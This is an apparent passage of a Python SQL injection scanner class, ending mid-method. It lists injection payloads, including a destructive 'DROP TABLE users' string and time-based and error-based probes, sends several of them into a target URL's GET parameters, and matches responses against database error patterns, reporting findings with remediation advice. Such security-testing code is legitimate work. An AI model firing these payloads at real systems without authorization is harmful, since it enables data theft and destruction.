import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import time
import re
import random

class SQLInjectionScanner:
    def __init__(self, session, timeout=30):
        self.session = session
        self.timeout = timeout
        self.sql_payloads = [
            # Basic injection payloads
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin'--",
            "admin'/*",
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "'; DROP TABLE users--",
            "1' AND 1=1--",
            "1' AND 1=2--",
            
            # Time-based payloads
            "'; WAITFOR DELAY '00:00:05'--",
            "'; SELECT SLEEP(5)--",
            "1'; SELECT pg_sleep(5)--",
            
            # Error-based payloads
            "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
            "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
        ]
        
        self.error_patterns = [
            # MySQL errors
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"MySQL server version",
            
            # PostgreSQL errors
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_.*",
            r"valid PostgreSQL result",
            r"PostgreSQL query failed",
            
            # SQLite errors
            r"SQLite/JDBCDriver",
            r"SQLite.Exception",
            r"System.Data.SQLite.SQLiteException",
            r"Warning.*sqlite_.*",
            r"sqlite3.OperationalError",
            
            # Generic SQL errors
            r"SQLSTATE.*42000",
            r"syntax error.*at.*line",
            r"ORA-[0-9]{5}",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_.*",
            r"Microsoft.*ODBC.*SQL",
            r"SQL Server.*Incorrect syntax"
        ]
    
    def scan_url(self, url):
        """Scan URL for SQL injection vulnerabilities"""
        vulnerabilities = []
        
        try:
            # Test GET parameters
            get_vulns = self._test_get_parameters(url)
            vulnerabilities.extend(get_vulns)
            
            # Test POST forms
            post_vulns = self._test_post_forms(url)
            vulnerabilities.extend(post_vulns)
            
        except Exception as e:
            print(f"Error scanning {url}: {str(e)}")
        
        return vulnerabilities
    
    def _test_get_parameters(self, url):
        """Test GET parameters for SQL injection"""
        vulnerabilities = []
        parsed_url = urlparse(url)
        
        if not parsed_url.query:
            return vulnerabilities
        
        params = parse_qs(parsed_url.query)
        
        for param_name, param_values in params.items():
            original_value = param_values[0] if param_values else ""
            
            # Test basic injection
            for payload in self.sql_payloads[:8]:  # Test first 8 payloads
                try:
                    # Create malicious URL
                    test_params = params.copy()
                    test_params[param_name] = [payload]
                    
                    new_query = urlencode(test_params, doseq=True)
                    test_url = urlunparse((
                        parsed_url.scheme, parsed_url.netloc, parsed_url.path,
                        parsed_url.params, new_query, parsed_url.fragment
                    ))
                    
                    # Make request
                    response = self.session.get(test_url, timeout=self.timeout)
                    
                    # Check for SQL errors
                    if self._detect_sql_error(response.text):
                        vulnerabilities.append({
                            'severity': 'high',
                            'title': f'SQL Injection in GET parameter: {param_name}',
                            'description': f'The parameter "{param_name}" appears to be vulnerable to SQL injection attacks. Error-based SQL injection detected.',
                            'url': test_url,
                            'payload': payload,
                            'remediation': 'Use parameterized queries or prepared statements. Validate and sanitize all user input. Implement proper error handling.'
                        })
                        break  # Don't test more payloads for this parameter
                    
                    # Check for time

